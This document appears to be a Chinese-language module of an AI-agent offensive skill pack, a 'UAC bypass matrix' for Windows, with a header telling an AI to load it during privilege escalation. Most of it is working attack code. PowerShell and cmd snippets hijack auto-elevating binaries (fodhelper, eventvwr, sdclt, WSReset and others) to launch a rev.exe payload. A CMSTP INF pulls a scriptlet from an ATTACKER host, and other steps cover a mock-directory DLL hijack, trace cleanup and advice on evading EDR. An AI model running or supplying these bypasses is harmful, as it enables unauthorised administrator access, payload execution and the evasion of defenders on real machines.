# UAC 绕过技术矩阵

> **AI 加载指令**：需要进行 UAC 绕过技术选择、自动提权二进制滥用以及伪造受信任目录技巧时加载本文。假定已加载主文档 [SKILL.md](./SKILL.md) 以了解通用 Windows 提权流程。UAC 绕过将你从中完整性级别 → 高完整性级别（本地管理员）。

---

## 1. UAC 基础

### 完整性级别

| 级别 | 令牌 | 访问权限 |
|---|---|---|
| **低** | 受限令牌 | 沙箱化（浏览器等） |
| **中** | 标准用户令牌 | 启用 UAC 的管理员用户默认级别 |
| **高** | 已提权管理员令牌 | 完整本地管理员权限（UAC 同意后） |
| **系统** | NT AUTHORITY\SYSTEM | 最高操作系统级访问权限 |

### UAC 设置（ConsentPromptBehaviorAdmin）

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
```

| 值 | 含义 | 可否绕过？ |
|---|---|---|
| 0 | 直接提升，不提示 | 无需绕过 |
| 1 | 在安全桌面提示输入凭据 | 困难 |
| 2 | 在安全桌面提示同意 | 困难 |
| 3 | 提示输入凭据 | 可行 |
| 4 | 提示同意 | 可行 |
| **5** | **对非 Windows 二进制提示同意（默认）** | **是 — 滥用自动提权** |

**关键点**：在默认设置（5）下，清单中带有 `autoElevate=true` 的 Microsoft 签名二进制程序会在不提示的情况下以提权方式运行。

---

## 2. UAC 绕过技术矩阵

| # | 技术 | 滥用的二进制 | 方法 | Win10 | Win11 | 检测风险 |
|---|---|---|---|---|---|---|
| 1 | **fodhelper** | `fodhelper.exe` | 注册表键劫持 | 是 | 已修补（近期版本） | 中 |
| 2 | **eventvwr** | `eventvwr.exe` | 注册表 `mscfile` shell\open | 是 | 部分可用 | 中 |
| 3 | **computerdefaults** | `computerdefaults.exe` | 注册表 `ms-settings` 委托 | 是 | 部分可用 | 中 |
| 4 | **sdclt** | `sdclt.exe` | App Paths + 隔离感知 | 是 | 部分可用 | 低 |
| 5 | **DiskCleanup** | `cleanmgr.exe` / schtask | 环境变量（TEMP 路径） | 是 | 是 | 低 |
| 6 | **伪造受信任目录** | 多种自动提权 EXE | 伪造 `C:\Windows \System32\` 路径 | 是 | 是 | 低 |
| 7 | **CMSTP** | `cmstp.exe` | 含命令执行的 INF 文件 | 是 | 是 | 中 |
| 8 | **WSReset** | `wsreset.exe` | 注册表 `ms-settings` 委托 | 是 | 是 | 低 |
| 9 | **SilentCleanup** | 计划任务 | 环境变量 DLL 劫持 | 是 | 部分可用 | 低 |

---

## 3. 详细绕过技术

### 3.1 fodhelper.exe 绕过

`fodhelper.exe` 会自动提权，并在启动前检查 `HKCU:\Software\Classes\ms-settings\Shell\Open\command`。

```powershell
# Set registry key to hijack execution
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe /c start C:\temp\rev.exe" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

# Trigger
Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden

# Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force
```

### 3.2 eventvwr.exe 绕过

`eventvwr.exe` 会优先查询 `HKCU:\Software\Classes\mscfile\shell\open\command`。

```powershell
New-Item -Path "HKCU:\Software\Classes\mscfile\shell\open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\mscfile\shell\open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"

Start-Process "C:\Windows\System32\eventvwr.exe"

Remove-Item -Path "HKCU:\Software\Classes\mscfile" -Recurse -Force
```

### 3.3 computerdefaults.exe 绕过

```powershell
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force

Start-Process "C:\Windows\System32\computerdefaults.exe"

Remove-Item -Path "HKCU:\Software\Classes\ms-settings" -Recurse -Force
```

### 3.4 sdclt.exe 绕过

```powershell
# sdclt.exe checks App Paths in HKCU
New-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Force
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Name "(default)" -Value "cmd.exe"
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Name "Path" -Value "/c C:\temp\rev.exe"

Start-Process "C:\Windows\System32\sdclt.exe"

Remove-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\App Paths\control.exe" -Recurse -Force
```

### 3.5 DiskCleanup / SilentCleanup 绕过

SilentCleanup 计划任务以最高权限运行 `cleanmgr.exe`，并继承用户的环境变量。

```cmd
# Set %TEMP% or %WINDIR% to controlled path
set __COMPAT_LAYER=RunAsInvoker
reg add "HKCU\Environment" /v "windir" /d "cmd.exe /c C:\temp\rev.exe &" /f

# Trigger the scheduled task
schtasks /run /tn \Microsoft\Windows\DiskCleanup\SilentCleanup /I

# Cleanup
reg delete "HKCU\Environment" /v "windir" /f
```

### 3.6 伪造受信任目录绕过

Windows 基于路径的信任检查存在缺陷：目录名中的尾随空格。

```cmd
# Create mock directory (note trailing space in "Windows ")
mkdir "C:\Windows \System32"

# Copy auto-elevate binary to fake path
copy C:\Windows\System32\fodhelper.exe "C:\Windows \System32\fodhelper.exe"

# Place malicious DLL in mock directory (DLL hijacking during auto-elevate)
# The binary loads from its directory first, bypassing real System32
copy C:\temp\propsys.dll "C:\Windows \System32\propsys.dll"

# Execute — auto-elevates (path passes trust check) and loads our DLL
"C:\Windows \System32\fodhelper.exe"
```

### 3.7 CMSTP.exe 绕过

```ini
; Save as evil.inf
[version]
Signature=$chicago$
AdvancedINF=2.5

[DefaultInstall_SingleUser]
UnRegisterOCXs=UnRegisterOCXSection

[UnRegisterOCXSection]
%11%\scrobj.dll,NI,http://ATTACKER/sct_payload.sct

[Strings]
AppAct = "SOFTWARE\Microsoft\Connection Manager"
ServiceName="Updater"
ShortSvcName="Updater"
```

```cmd
# Execute (auto-elevates via COM interface)
cmstp.exe /s /ns C:\temp\evil.inf
```

### 3.8 WSReset.exe 绕过

```powershell
New-Item -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Name "(default)" -Value "cmd.exe /c C:\temp\rev.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635ber5p5gdqk2gm93\Shell\open\command" -Name "DelegateExecute" -Value "" -Force

Start-Process "C:\Windows\System32\wsreset.exe"
```

---

## 4. UACME 工具参考

[UACME](https://github.com/hfiref0x/UACME) 实现了 70 多种绕过方法。

```cmd
# Akagi64.exe <method_number> <command>
Akagi64.exe 23 cmd.exe        & REM Method 23: sdclt bypass
Akagi64.exe 33 cmd.exe        & REM Method 33: fodhelper bypass
Akagi64.exe 34 cmd.exe        & REM Method 34: computerdefaults
Akagi64.exe 61 cmd.exe        & REM Method 61: wsreset bypass
```

---

## 5. UAC 绕过决策树

```
Need high integrity from medium integrity?
│
├── Check UAC level
│   ├── ConsentPromptBehaviorAdmin = 0 → no bypass needed
│   └── Default (5) → auto-elevate abuse possible
│
├── Windows 10 (any build)?
│   ├── Try fodhelper (simplest, most reliable)
│   ├── If patched → wsreset or computerdefaults
│   ├── If those fail → mock trusted directory + DLL hijack
│   └── DiskCleanup / SilentCleanup (environment variable)
│
├── Windows 11?
│   ├── wsreset (still works on many builds)
│   ├── Mock trusted directory (reliable)
│   ├── CMSTP (if .inf execution allowed)
│   └── DiskCleanup / SilentCleanup
│
├── Defender/EDR blocking registry writes?
│   ├── Mock trusted directory (no registry needed)
│   └── CMSTP with remote .sct payload
│
└── All auto-elevate bypasses fail?
    ├── Check for vulnerable third-party services (runs elevated)
    ├── Exploit SeImpersonate if available (skip UAC entirely)
    └── Look for scheduled tasks running as admin
```
